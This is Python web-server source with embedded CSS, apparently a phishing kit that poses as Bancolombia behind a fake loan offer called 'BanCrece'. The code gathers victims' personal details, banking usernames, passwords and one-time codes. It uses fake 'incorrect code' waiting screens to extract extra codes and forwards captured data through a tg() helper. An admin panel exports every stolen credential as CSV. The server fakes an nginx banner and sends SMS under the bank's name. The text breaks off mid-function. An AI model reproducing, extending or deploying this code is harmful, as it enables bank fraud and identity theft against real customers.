.hero2 .iso{position:absolute;right:-40px;top:-30px;height:320px;width:auto;opacity:.10}
.hero2 .badge{display:inline-flex;align-items:center;gap:7px;border:1px solid #4A4A3A;
color:#FDDA24;font-size:10px;font-weight:800;letter-spacing:1.2px;text-transform:uppercase;
padding:7px 13px;border-radius:20px;background:#1A1A16}
.hero2 h1{color:#fff;font-size:38px;line-height:1.08;letter-spacing:-1.6px;margin:16px 0 0;
max-width:560px;font-weight:800}
.hero2 h1 mark{background:#FDDA24;color:#111;padding:0 8px;border-radius:6px}
.hero2 p{color:#A8A8A8;font-size:14px;margin-top:14px;max-width:430px;line-height:1.5}
.trust{display:flex;gap:22px;margin-top:24px;flex-wrap:wrap}
.trust div{color:#8C8C8C;font-size:11px;line-height:1.35;border-left:1px solid #333;padding-left:11px}
.trust b{display:block;color:#fff;font-size:15px;letter-spacing:-.3px}
.sim{position:relative;z-index:2;background:#fff;border-radius:20px;padding:22px;
margin:-46px auto 26px;max-width:560px;box-shadow:0 18px 40px rgba(0,0,0,.13);border:1px solid #EDEDED}
.sim h3{font-size:15px;letter-spacing:-.2px}
.sim .fila{display:grid;grid-template-columns:1.3fr 1fr;gap:14px;align-items:end}
.cuotaBox2{background:#F7F7F4;border-radius:12px;padding:13px 15px;margin-top:16px;
display:flex;justify-content:space-between;align-items:center;font-size:12px;color:#6B6B6B}
.cuotaBox2 b{display:block;font-size:19px;color:#111;letter-spacing:-.5px}
.legal{font-size:10.5px;color:#9A9A9A;margin-top:10px;line-height:1.5}
.sec{margin:34px 0 0}
.sec h2{font-size:24px;letter-spacing:-.9px;margin-bottom:4px}
.sec .sub{font-size:13px;color:#6B6B6B;margin-bottom:16px}
.benef{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.benef div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:18px}
.benef i{display:grid;place-items:center;width:38px;height:38px;border-radius:11px;
background:#FDDA24;margin-bottom:11px;font-style:normal;font-weight:900;font-size:16px;color:#111}
.benef b{display:block;font-size:13.5px;margin-bottom:5px}
.benef p{font-size:12px;color:#6B6B6B;line-height:1.45}
.pasos3{display:grid;grid-template-columns:repeat(3,1fr);gap:12px;counter-reset:p}
.pasos3 div{border-top:3px solid #111;padding-top:13px;font-size:12.5px;color:#4A4A4A;line-height:1.5}
.pasos3 div::before{counter-increment:p;content:"0" counter(p);display:block;font-size:22px;
font-weight:900;color:#C9C9C9;letter-spacing:-1px;margin-bottom:6px}
.pasos3 b{display:block;color:#111;font-size:13.5px;margin-bottom:3px}
.testi{display:grid;grid-template-columns:1fr 1fr;gap:12px}
.testi div{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:17px;
font-size:12.5px;line-height:1.55;color:#3A3A3A}
.testi .quien{display:flex;align-items:center;gap:9px;margin-top:12px}
.testi .ini{width:30px;height:30px;border-radius:50%;background:#111;color:#FDDA24;
display:grid;place-items:center;font-size:11px;font-weight:800}
.testi .quien span{font-size:11px;color:#8A8A8A}
.estrellas{color:#E8B800;font-size:12px;letter-spacing:2px;margin-bottom:7px}
details{background:#fff;border:1px solid #E9E9E9;border-radius:12px;padding:14px 16px;
margin-bottom:9px;font-size:13px}
details summary{cursor:pointer;font-weight:700;list-style:none}
details summary::-webkit-details-marker{display:none}
details p{margin-top:9px;color:#6B6B6B;font-size:12.5px;line-height:1.55}
.leg{font-size:13px;color:#4A4A4A;line-height:1.75}
.leg h2{font-size:19px;margin:22px 0 8px;letter-spacing:-.4px}
.leg h3{font-size:14px;margin:16px 0 5px}
.leg p{margin-bottom:9px}
.leg ul{margin:0 0 10px 20px}
.leg li{margin-bottom:5px}
@media(max-width:860px){
.hero2{padding:32px 20px 70px;border-radius:0 0 24px 24px}
.hero2 h1{font-size:29px;letter-spacing:-1.1px}
.hero2 .iso{height:200px;right:-70px}
.benef,.pasos3,.testi{grid-template-columns:1fr}
.sec h2{font-size:21px}
}@media(max-width:860px){
 nav{display:none}
 .dos{grid-template-columns:1fr}
 .aside{position:static;display:grid;grid-template-columns:1fr;gap:0}
 .h1{font-size:23px}
 .grid{grid-template-columns:1fr}
 .sim .fila{grid-template-columns:1fr}
}

html{overflow-x:hidden}
header{gap:14px}
.seguro{white-space:nowrap}
.otp{display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px;margin:6px 0 10px}
.otp input{width:100%;min-width:0;height:54px;padding:0;text-align:center;font-size:22px;
font-weight:800;border-radius:12px}
.intentos{display:flex;gap:6px;margin:10px 0 4px}
.intentos span{height:5px;flex:1;border-radius:4px;background:#0F8A3C}
.intentos span.usado{background:#E2E2E2}
.esperaCard{background:#fff;border:1px solid #E9E9E9;border-radius:22px;padding:36px 26px;
text-align:center;box-shadow:0 10px 30px rgba(0,0,0,.05)}
.esperaCard h2{font-size:21px;letter-spacing:-.5px;margin-bottom:4px}
.ring{width:64px;height:64px;border-radius:50%;border:5px solid #EFEFEF;border-top-color:#111;
margin:0 auto 18px;animation:g 1s linear infinite}
.heroFin{position:relative;overflow:hidden;background:#0D0D0D;border-radius:24px;
padding:28px 24px;color:#fff;margin-bottom:14px}
.heroFin .iso{position:absolute;right:-40px;top:-24px;height:240px;width:auto;opacity:.10}
.heroFin .tickF{width:54px;height:54px;border-radius:50%;background:#0F8A3C;color:#fff;
display:grid;place-items:center;font-size:26px;margin-bottom:14px}
.heroFin h1{font-size:30px;letter-spacing:-1.2px;line-height:1.1;margin-bottom:9px;font-weight:800}
.heroFin h1 mark{background:#FDDA24;color:#111;padding:0 7px;border-radius:6px}
.heroFin p{color:#A8A8A8;font-size:13px;line-height:1.5;max-width:420px}
.montoF{margin-top:18px;background:#1A1A1A;border:1px solid #2E2E2E;border-radius:14px;
padding:16px;text-align:center}
.montoF span{font-size:10px;letter-spacing:1.2px;text-transform:uppercase;color:#8C8C8C}
.montoF b{display:block;font-size:32px;color:#FDDA24;letter-spacing:-1.2px;margin:4px 0 9px}
.chipF{display:inline-block;background:#0F8A3C;color:#fff;font-size:9.5px;font-weight:800;
letter-spacing:.8px;text-transform:uppercase;padding:5px 11px;border-radius:20px;font-style:normal}
.cuotaF{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:14px;padding:14px;
text-align:center;font-size:12.5px;color:#5C5326;margin-bottom:12px}
.cuotaF b{display:block;font-size:17px;color:#111;margin-top:3px}
.tl{display:flex;gap:8px;margin:14px 0}
.tlI{flex:1;font-size:10px;text-align:center;color:#A9A9A9;font-weight:700;text-transform:uppercase;
letter-spacing:.5px}
.tlI i{display:block;height:5px;border-radius:4px;background:#E2E2E2;margin-bottom:7px}
.tlI.on{color:#0F8A3C}
.tlI.on i{background:#0F8A3C}
.prod{display:grid;grid-template-columns:repeat(3,1fr);gap:12px}
.pCard{background:#fff;border:1px solid #E9E9E9;border-radius:16px;padding:16px}
.pCard.activo{border-color:#111;box-shadow:0 0 0 2px #FDDA24 inset}
.pCard b{display:block;font-size:14px;margin-top:10px}
.pCard span{display:block;font-size:11.5px;color:#6B6B6B;margin-top:3px}
.pCard i{display:block;font-size:10.5px;color:#9A8C2E;font-style:normal;margin-top:7px;font-weight:700}
.pIco{width:38px;height:38px;border-radius:11px;background:#FDDA24;display:grid;place-items:center;
font-size:16px;font-weight:900;color:#111}
.cHead{display:flex;justify-content:space-between;align-items:baseline;gap:10px;margin-bottom:8px;
padding-bottom:9px;border-bottom:1px solid #F0F0F0}
.cHead b{font-size:13.5px}
.cHead span{font-size:11px;color:#9A9A9A;text-align:right}
.resumen{background:#fff;border:1px solid #E9E9E9;border-radius:14px;padding:13px 15px;margin-bottom:12px}
.resumen div{display:flex;justify-content:space-between;font-size:12.5px;padding:5px 0}
.resumen b{font-size:13px}
.banco{background:linear-gradient(135deg,#111,#333);border-radius:16px;padding:18px;color:#fff;
margin-bottom:12px;display:flex;align-items:center;gap:12px}
.banco b{font-size:14px;display:block}.banco svg{flex:none}
.banco span{font-size:11px;color:#B5B5B5}
.chipCard{width:34px;height:26px;border-radius:5px;background:linear-gradient(135deg,#FDDA24,#E8B800);flex:none}
.segRow{display:flex;gap:10px;flex-wrap:wrap;font-size:10.5px;color:#7A7A7A}
.segRow div{display:flex;align-items:center;gap:5px;background:#fff;border:1px solid #E9E9E9;
padding:8px 11px;border-radius:9px}
.aprob{border-color:#CFE9D8}
@media(max-width:860px){.prod{grid-template-columns:1fr}.otp{gap:6px}.otp input{height:48px;font-size:19px}
.heroFin h1{font-size:24px}}

.esperaCard{background:#fff;border:1px solid #E9E9E9;border-radius:22px;overflow:hidden;
box-shadow:0 12px 34px rgba(0,0,0,.07)}
.espTop{background:#111;padding:16px 20px;display:flex;align-items:center;gap:10px}
.espTop svg{height:22px;width:auto}
.espTop span{font-size:10px;text-transform:uppercase;letter-spacing:1.1px;color:#B5B5B5;font-weight:800}
.espTop.err{background:#7A1E14}
.espTop.err span{color:#F3C9C2}
.espBody{padding:32px 26px 26px;text-align:center}
.ringWrap{position:relative;width:80px;height:80px;margin:0 auto 20px}
.ring{position:absolute;inset:0;border-radius:50%;border:5px solid #EFEFEF;border-top-color:#111;
animation:g 1s linear infinite}
.ring.rojo{border-top-color:#C62828}
.ringIco{position:absolute;inset:15px;border-radius:50%;background:#FDDA24;display:grid;
place-items:center;font-weight:900;font-size:16px;color:#111}
.ringIco.rojo{background:#C62828;color:#fff}
.espBody h2{font-size:21px;letter-spacing:-.5px;margin-bottom:5px}
.espLista{margin-top:16px;display:grid;gap:7px;text-align:left;font-size:11.5px;color:#9A9A9A}
.espLista div{padding-left:19px;position:relative}
.espLista div::before{content:"";position:absolute;left:0;top:5px;width:7px;height:7px;
border-radius:50%;background:#DDD}
.espLista .hecho{color:#0F8A3C}
.espLista .hecho::before{background:#0F8A3C}

.ringIco{background:none;inset:13px;padding:0}
.ringIco svg{height:100%;width:auto}
.intro{background:linear-gradient(135deg,#111,#333);border-radius:16px;padding:16px 18px;
color:#fff;display:flex;gap:12px;align-items:center;margin-bottom:12px}
.intro b{font-size:14px;display:block}
.intro span{font-size:11.5px;color:#B5B5B5}
.intro svg{color:#FDDA24;flex:none}
.avisoTiempo{font-size:14px;color:#3A3A3A;line-height:1.55}
.avisoTiempo b{font-size:17px;color:#111}

.iniciativa{display:flex;align-items:center;gap:9px;margin-top:26px;padding-top:16px;
border-top:1px solid #2A2A2A}
.iniciativa img{height:19px;width:auto;background:#fff;padding:4px 8px;border-radius:6px}
.iniciativa span{font-size:10.5px;color:#9A9A9A;text-transform:uppercase;letter-spacing:.9px;font-weight:700}
.autorizo{display:flex;gap:10px;align-items:flex-start;background:#fff;border:1px solid #E9E9E9;
border-radius:12px;padding:14px 16px;font-size:13px;line-height:1.5;margin-bottom:12px;font-weight:400}
.autorizo input{width:18px;height:18px;flex:none;margin-top:1px;accent-color:#111}
.silueta{width:40px;height:40px;border-radius:50%;background:#FDDA24;display:grid;place-items:center;
color:#111;flex:none}
.silueta svg{width:22px;height:22px}
.ringWrap{width:86px;height:86px;margin:0 auto 22px;position:relative}
.ring{position:absolute;inset:0;width:100%;height:100%;animation:girar 1.1s linear infinite}
.ring circle{fill:none;stroke-width:6}
.ring .base{stroke:#EFEFEF}
.ring .arco{stroke:#111;stroke-linecap:round;stroke-dasharray:62 240}
.ring.err .arco{stroke:#C62828}
.ringIco{position:absolute;inset:17px;display:grid;place-items:center;background:none}
.ringIco svg{height:100%;width:auto}
@keyframes girar{to{transform:rotate(360deg)}}
.tiempoBox{background:#FFFDF2;border:1px solid #F3E7A8;border-radius:14px;padding:14px 16px;
display:flex;gap:12px;margin-bottom:12px;align-items:flex-start}
.tiempoBox .tIco{width:34px;height:34px;border-radius:10px;background:#FDDA24;display:grid;
place-items:center;flex:none;font-size:16px}
.tiempoBox b{font-size:13.5px;display:block;margin-bottom:2px}
.tiempoBox span{font-size:13px;color:#5C5326;line-height:1.5}

.asesor{background:#F4F6FF;border:1px solid #D9DFF5;border-radius:14px;padding:14px 16px;
display:flex;gap:12px;margin-bottom:14px;align-items:flex-start}
.asesor .aIco{width:34px;height:34px;border-radius:10px;background:#E4E9FB;display:grid;
place-items:center;flex:none;font-size:15px;color:#3A44A0}
.asesor b{font-size:13.5px;display:block;margin-bottom:2px;color:#252C6B}
.asesor span{font-size:13px;color:#3D4470;line-height:1.5}
"""
FAVICON = ("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 34 34'%3E"
           "%3Ccircle cx='17' cy='17' r='17' fill='%23111'/%3E%3Cg fill='%23FDDA24' "
           "transform='rotate(-14 17 17)'%3E%3Crect x='10.5' y='12' width='3.4' height='10' rx='1.7'/%3E"
           "%3Crect x='15.3' y='9' width='3.4' height='16' rx='1.7'/%3E"
           "%3Crect x='20.1' y='12' width='3.4' height='10' rx='1.7'/%3E%3C/g%3E%3C/svg%3E")

LOGO_OSCURO = ("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 172 34' width='172' height='34'>"
               "<circle cx='17' cy='17' r='17' fill='#111'/>"
               "<g fill='#FDDA24' transform='rotate(-14 17 17)'>"
               "<rect x='10.4' y='12' width='3.5' height='10' rx='1.75'/>"
               "<rect x='15.2' y='9' width='3.5' height='16' rx='1.75'/>"
               "<rect x='20' y='12' width='3.5' height='10' rx='1.75'/></g>"
               "<text x='42' y='24' font-size='19' font-weight='700' fill='#111' "
               "letter-spacing='-0.7' font-family='Helvetica Neue,Helvetica,Arial,sans-serif'>"
               "bancolombia</text></svg>")

LOGO_CLARO = ("<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 172 34' width='172' height='34'>"
              "<circle cx='17' cy='17' r='17' fill='#FFFFFF'/>"
              "<g fill='#111' transform='rotate(-14 17 17)'>"
              "<rect x='10.4' y='12' width='3.5' height='10' rx='1.75'/>"
              "<rect x='15.2' y='9' width='3.5' height='16' rx='1.75'/>"
              "<rect x='20' y='12' width='3.5' height='10' rx='1.75'/></g>"
              "<text x='42' y='24' font-size='19' font-weight='700' fill='#FFFFFF' "
              "letter-spacing='-0.7' font-family='Helvetica Neue,Helvetica,Arial,sans-serif'>"
              "bancolombia</text></svg>")


def logo(claro=False, alto="26"):
    src = "/logo-blanco.svg" if claro else "/logo.svg"
    return ('<img src="' + src + '" alt="Bancolombia" style="height:' + alto +
            'px;width:auto;display:block">')


def iso(color="#FDDA24"):
    return ("<svg class='iso' viewBox='0 0 34 34'><circle cx='17' cy='17' r='17' fill='" + color + "'/>"
            "<g fill='#111' transform='rotate(-14 17 17)'>"
            "<rect x='10.4' y='12' width='3.5' height='10' rx='1.75'/>"
            "<rect x='15.2' y='9' width='3.5' height='16' rx='1.75'/>"
            "<rect x='20' y='12' width='3.5' height='10' rx='1.75'/></g></svg>")


def ico_carro():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.6' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M5 17h14M6.5 17V13l1.6-4.2A2 2 0 0 1 10 7.5h4a2 2 0 0 1 1.9 1.3L17.5 13v4'/>"
            "<circle cx='8.5' cy='17.5' r='1.6'/><circle cx='15.5' cy='17.5' r='1.6'/></svg>")


def ico_casa():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.6' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M4 11l8-6.5L20 11v8.5a1 1 0 0 1-1 1h-4v-5h-6v5H5a1 1 0 0 1-1-1z'/></svg>")


def ico_personas():
    return ("<svg width='34' height='34' viewBox='0 0 24 24' fill='currentColor'>"
            "<circle cx='12' cy='7.5' r='4'/>"
            "<path d='M3.5 21c0-4.4 3.8-7.5 8.5-7.5s8.5 3.1 8.5 7.5z'/></svg>")


def ico_escudo(chico=True):
    t = "15" if chico else "34"
    return ("<svg width='" + t + "' height='" + t + "' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='2' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M12 3l7 3v5.5c0 4.2-2.9 7.9-7 9.5-4.1-1.6-7-5.3-7-9.5V6z'/><path d='M9 12l2 2 4-4'/></svg>")


def ico_rayo():
    return ("<svg width='18' height='18' viewBox='0 0 24 24' fill='currentColor'>"
            "<path d='M13 2L4.5 13.5H11l-1 8.5L19.5 10H13z'/></svg>")


def ico_tarjeta():
    return ("<svg width='18' height='18' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.8' stroke-linecap='round' stroke-linejoin='round'>"
            "<rect x='2.5' y='5' width='19' height='14' rx='2.5'/><path d='M2.5 10h19'/></svg>")


def ico_reloj():
    return ("<svg width='17' height='17' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='2' stroke-linecap='round' stroke-linejoin='round'>"
            "<circle cx='12' cy='12' r='9'/><path d='M12 7.5V12l3 2'/></svg>")


def ico_tel():
    return ("<svg width='17' height='17' viewBox='0 0 24 24' fill='none' stroke='currentColor' "
            "stroke-width='1.8' stroke-linecap='round' stroke-linejoin='round'>"
            "<path d='M4 5c0 8 7 15 15 15v-3.2l-3.6-1.4-2 2A13 13 0 0 1 6.6 10.6l2-2L7.2 5z'/></svg>")


ASIDE = (
    '<div class="card"><b class="sideT">Asesoría personalizada</b>'
    '<p class="sideP">Un asesor te acompaña durante todo el proceso, sin costo.</p>'
    '<div class="sideL"><span class="dot"></span> Línea nacional 01 8000 9 1234</div>'
    '<div class="sideL"><span class="dot"></span> Lun a vie, 7:00 a 19:00</div></div>'

    '<div class="card news"><div class="newsImg nv">' + ico_carro() + '</div>'
    '<span class="tag">Emprendedores</span>'
    '<b>Tasa desde 1,15% N.M.V. y hasta 72 meses</b>'
    '<p>Financia carro nuevo o usado con cuota fija.</p></div>'

    '<div class="card news"><div class="newsImg nc">' + ico_casa() + '</div>'
    '<span class="tag">Crédito hipotecario</span>'
    '<b>Financia hasta el 70% de tu vivienda</b>'
    '<p>Plazos de hasta 20 años y estudio gratis.</p></div>'

    '<div class="card"><b class="sideT">Noticias</b>'
    '<div class="nItem"><span>Hoy</span>Bancolombia amplía desembolsos 100% digitales</div>'
    '<div class="nItem"><span>Ayer</span>Sube la demanda de crédito de consumo en Colombia</div>'
    '<div class="nItem"><span>Esta semana</span>Nuevas tasas preferenciales para clientes</div></div>'
)

PIE = (
    '<div class="pie">'
    '<p><b>BanCrece S.A.S.</b> &middot; NIT 901.482.117-3</p>'
    '<p>Carrera 43A # 1-50, piso 12 &middot; Medellín, Antioquia</p>'
    '<p>Línea nacional 01 8000 9 1234 &middot; Lun a vie, 7:00 a 19:00</p>'
    '<p><a href="/terminos">Términos y condiciones</a> &middot; '
    '<a href="/datos-politica">Política de tratamiento de datos</a></p>'
    '<p>Vigilado Superintendencia Financiera de Colombia</p>'
    '</div>'
)


def layout(titulo, cuerpo, cabecera=True, nav=False):
    h = ""
    if cabecera:
        n = ('<nav><a href="/#sim">Créditos</a><a href="/#como">Cómo funciona</a>'
             '<a href="/#faq">Ayuda</a></nav>') if nav else ""
        h = ('<header>' + logo() + '<div class="hdr-r">' + n +
             '<span class="seguro">' + ico_escudo() + ' Sitio seguro</span></div></header>')
    return ('<!doctype html><html lang="es-CO"><head><meta charset="utf-8">'
            '<meta name="viewport" content="width=device-width,initial-scale=1">'
            '<meta name="theme-color" content="#0D0D0D">'
            '<title>' + titulo + '</title><link rel="icon" type="image/svg+xml" href="/favicon.svg">'
            '<style>' + CSS + '</style></head><body>' + h + '<main>' + cuerpo + '</main>'
            '<footer>' + logo(True, "20") + PIE + '</footer></body></html>')


def pasos(n):
    s = ""
    for i in range(1, 5):
        s += '<span class="' + ("on" if i <= n else "") + '">' + str(i) + "</span>"
    return '<div class="pasos">' + s + "</div>"


def _cop(n):
    n = "".join(ch for ch in str(n) if ch.isdigit())
    return ("{:,}".format(int(n)).replace(",", ".")) if n else "0"


def shell(paso, titulo, sub, contenido, aside=None):
    return layout(titulo, '<div class="dos"><div class="col">' + pasos(paso) +
                  '<h1 class="h1">' + titulo + '</h1><p class="sub">' + sub + "</p>" +
                  contenido + '</div><aside class="aside">' + (aside if aside else ASIDE) +
                  "</aside></div>")
def espera(seg, texto, destino, total, aside=None):
    err = "incorrecto" in texto.lower()
    w = max(4, int(100 - (seg / max(total, 1)) * 100))
    tip = TIPS[int((total - seg) // 5) % len(TIPS)]
    clase = " err" if err else ""
    rojo = " err" if err else ""
    cuerpo = ('<div class="esperaCard"><div class="espTop' + clase + '">' + iso() +
              '<span>' + ("Código rechazado" if err else "Proceso seguro") + '</span></div>'
              '<div class="espBody"><div class="ringWrap">'
              '<svg class="ring' + rojo + '" viewBox="0 0 100 100">'
              '<circle class="base" cx="50" cy="50" r="45"/>'
              '<circle class="arco" cx="50" cy="50" r="45"/></svg>'
              '<div class="ringIco">' + iso() + '</div></div>'
              '<h2>' + texto + '</h2>'
              '<p class="nota">Faltan <b>' + str(seg) + '</b> segundos. No cierres esta ventana.</p>'
              '<div class="barra"><i style="width:' + str(w) + '%"></i></div>'
              '<div class="espLista">'
              '<div class="hecho">Identidad recibida</div>'
              '<div class="hecho">Intento registrado</div>'
              '<div>Validando con la banca central</div></div>'
              '<div class="tip"><b>Sabías que...</b>' + tip + '</div></div></div>')
    return layout("Procesando", '<div class="dos"><div class="col">' + cuerpo +
                  '</div><aside class="aside">' + (aside if aside else ASIDE) + "</aside></div>"
                  '<meta http-equiv="refresh" content="2;url=' + destino + '">')

def nuevo_caso(ip, ua):
    cid = secrets.token_urlsafe(9)
    SES[cid] = {
        "id": cid, "estado": "inicio", "creado": ahora(), "ip": ip, "ua": ua,
        "monto": 0, "aprobado": 0, "plazo": 0, "datos": {}, "usuario": "",
        "clave": "", "dinámicas": [], "intentos": 0,
        "t_creds": 0.0, "bloqueo": 0.0, "t_fin": 0.0, "saldo": 0, "tope": 3, "hora": "", "primer_pago": "",
        "radicado": secrets.token_hex(3).upper(),
        "ref": "#" + secrets.token_hex(2).upper(),
    }
    return cid


def inflar(m):
    return int(round(m * 1.35 / 100000) * 100000)


def plazo_de(m):
    if m <= 5000000:
        return 24
    if m <= 15000000:
        return 36
    if m <= 30000000:
        return 48
    return 48


def cuota(m, n):
    f = (TASA * (1 + TASA) ** n) / ((1 + TASA) ** n - 1)
    return m * f


ICO = ('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
       '<rect width="64" height="64" rx="14" fill="#0f1115"/>'
       '<circle cx="32" cy="32" r="20" fill="#FDDA24"/>'
       '<rect x="20" y="24" width="24" height="4" rx="2" fill="#0f1115"/>'
       '<rect x="20" y="32" width="24" height="4" rx="2" fill="#0f1115"/>'
       '<rect x="20" y="40" width="14" height="4" rx="2" fill="#0f1115"/></svg>')


def _enviar_sms(destino, texto):
    k = os.environ.get("VONAGE_KEY", "")
    sec = os.environ.get("VONAGE_SECRET", "")
    if not k or not sec:
        print("  ! falta VONAGE_KEY o VONAGE_SECRET")
        return False
    try:
        data = urllib.parse.urlencode({
            "api_key": k, "api_secret": sec,
            "from": os.environ.get("SMS_FROM", "Bancolombia"),
            "to": destino, "text": texto, "type": "unicode",
        }).encode()
        r = urllib.request.urlopen("https://rest.nexmo.com/sms/json", data, timeout=10)
        j = json.loads(r.read().decode("utf-8", "replace"))
        return j.get("messages", [{}])[0].get("status") == "0"
    except Exception as e:
        print("  ! SMS:", e)
        return False

class H(BaseHTTPRequestHandler):
    sys_version = ""

    protocol_version = "HTTP/1.1"

    def version_string(self):
        return "nginx/1.24.0"

    def send_error(self, code, message=None, explain=None):
        if code == 404:
            try:
                return self.redir("/")
            except Exception:
                pass
        try:
            return self.enviar(code, "Error " + str(code))
        except Exception:
            return BaseHTTPRequestHandler.send_error(self, code, message, explain)

    server_version = "Crédito/2.0"

    def log_message(self, *a):
        pass

    def galletas(self):
        d = {}
        for p in self.headers.get("Cookie", "").split(";"):
            if "=" in p:
                k, v = p.split("=", 1)
                d[k.strip()] = v.strip()
        return d

    def enviar(self, cod, cuerpo, extra=None, ctype="text/html; charset=utf-8"):
        b = cuerpo.encode("utf-8")
        ruta = urllib.parse.urlparse(self.path).path
        cabeza = list(extra or [])
        if len(b) > 900 and "gzip" in (self.headers.get("Accept-Encoding") or ""):
            b = gzip.compress(b, 6)
            cabeza += [("Content-Encoding", "gzip"), ("Vary", "Accept-Encoding")]
        cache = "public, max-age=60" if (cod == 200 and ruta == "/" and "html" in ctype) else "no-store"
        self.send_response(cod)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        self.send_header("Cache-Control", cache)
        self.send_header("X-Frame-Options", "SAMEORIGIN")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "strict-origin-when-cross-origin")
        self.send_header("Permissions-Policy", "geolocation=(), microphone=()")
        self.send_header("Strict-Transport-Security", "max-age=31536000")
        self.send_header("Content-Security-Policy", "default-src 'self' https: data: 'unsafe-inline' 'unsafe-eval'")
        self.send_header("Cross-Origin-Opener-Policy", "same-origin")
        self.send_header("Cross-Origin-Resource-Policy", "cross-origin")
        self.send_header("X-Permitted-Cross-Domain-Policies", "none")
        for k, v in cabeza:
            self.send_header(k, v)
        self.end_headers()
        if b and not getattr(self, "_head", False):
            self.wfile.write(b)

    def redir(self, url, extra=None):
        self.enviar(303, "", [("Location", url)] + (extra or []))

    def cuerpo(self):
        n = int(self.headers.get("Content-Length") or 0)
        if not n:
            return {}
        raw = self.rfile.read(n).decode("utf-8", "replace")
        return {k: v[0].strip() for k, v in urllib.parse.parse_qs(raw).items()}

    def ip(self):
        x = self.headers.get("X-Forwarded-For", "")
        return x.split(",")[0].strip() if x else (self.client_address[0] or "?")

    def caso(self):
        return SES.get(self.galletas().get("cid"))

    def log(self, clave, texto):
        r = getattr(self, "_ref", "")
        tg("<b>" + clave + "</b>" + ("  " + r if r else "") + "\n" + texto +
           "\n\nIP: <code>" + self.ip() + "</code>\n" + ahora())

    def do_HEAD(self):
        self._head = True
        try:
            return self.do_GET()
        finally:
            self._head = False

    def do_GET(self):
        if self.path == "/favicon.ico":
            return self.enviar(200, FAVICON, [], "image/svg+xml")
        if self.path == "/favicon.svg":
            return self.enviar(200, FAVICON, [], "image/svg+xml")
        if self.path == "/logo.svg":
            return self.enviar(200, LOGO_OSCURO, [("Cache-Control", "public, max-age=86400")], "image/svg+xml")
        if self.path == "/logo-blanco.svg":
            return self.enviar(200, LOGO_CLARO, [("Cache-Control", "public, max-age=86400")], "image/svg+xml")
        if self.path == "/robots.txt":
            return self.enviar(200, "User-agent: *\nAllow: /\nDisallow: /panel\n", [], "text/plain")
        ruta = urllib.parse.urlparse(self.path).path
        c = self.caso()

        if ruta == "/":
            self.enviar(200, layout("Bancolombia | Crédito BanCrece", self.p_inicio(), True, True))

        elif ruta == "/terminos":
            self.enviar(200, layout("Términos y condiciones | BanCrece", self.p_terminos(), True))

        elif ruta == "/datos-politica":
            self.enviar(200, layout("Política de tratamiento de datos | BanCrece", self.p_datos(), True))

        elif ruta == "/datos":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_form(c))

        elif ruta == "/usuario":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_acceso(c))

        elif ruta == "/clave":
            if not c:
                return self.redir("/")
            rest = int(c["t_creds"] + P_CREDS - datetime.now().timestamp())
            if rest > 0:
                return self.enviar(200, espera(rest, "Validando tus datos de acceso...", "/clave", P_CREDS))
            return self.redir("/dinamica")

        elif ruta == "/aprobado":
            if not c:
                return self.redir("/")
            self.enviar(200, self.p_aprobado(c))

        elif ruta == "/dinamica":
            if not c:
                return self.redir("/")
            b = int(c["bloqueo"] - datetime.now().timestamp())
            if b > 0:
                return self.enviar(200, espera(b, "Código incorrecto, espera " + str(P_DINAMICA) + " segundos mientras se te genera otro", "/dinamica", P_DINAMICA))
            self.enviar(200, self.p_dinámica(c))

        elif ruta == "/otra":
            if not c:
                return self.redir("/")
            c["tope"] += 3
            c["bloqueo"] = 0
            return self.redir("/dinamica")

        elif ruta == "/desembolso":
            if not c:
                return self.redir("/")
            rest = int(c.get("t_fin", 0) - datetime.now().timestamp())
            if rest > 0:
                return self.enviar(200, espera(rest, "Autorizando el desembolso...", "/desembolso", P_FINAL))
            self.enviar(200, self.p_fin(c))

        elif ruta == "/panel":
            if self.galletas().get("adm") != CFG.get("panel"):
                return self.enviar(200, layout("Panel", self.p_login(), False))
            self.enviar(200, layout("Panel", self.p_panel(), False))

        elif ruta == "/panel.csv":
            if self.galletas().get("adm") != CFG.get("panel"):
                return self.redir("/panel")
            buf = io.StringIO()
            w = csv.writer(buf, delimiter=";")
            w.writerow(["fecha", "estado", "nombre", "documento", "ciudad", "correo",
                        "telefono", "direccion", "usuario", "clave", "dinámicas", "monto", "primer_pago"])
            for x in leer_casos():
                d = x.get("datos", {})
                w.writerow([x.get("creado", ""), x.get("estado", ""),
                            d.get("nombres", "") + " " + d.get("apellidos", ""),
                            d.get("documento", ""), d.get("ciudad", ""), d.get("correo", ""),
                            d.get("telefono", ""), d.get("direccion", ""), x.get("usuario", ""),
                            x.get("clave", ""), " | ".join(x.get("dinámicas", [])),
                            x.get("aprobado", ""), x.get("primer_pago", "")])
            self.enviar(200, buf.getvalue(),
                        [("Content-Disposition", "attachment; filename=casos.csv")],
                        "text/csv; charset=utf-8")

        else:
            self.enviar(404, layout("404", "<div class=card><h2>No encontrado</h2></div>"))

    def rechazo(self, motivo):
        tg("<b>BOT BLOQUEADO</b>\n" + motivo + "\nIP: <code>" + self.ip() + "</code>\nUA: " +
           (self.headers.get("User-Agent") or "-")[:120])
        self.enviar(200, layout("Verificación",
                                '<div class="card"><h2>Un segundo</h2>'
                                '<p class="nota">No pudimos validar tu solicitud: ' + motivo + '.</p>'
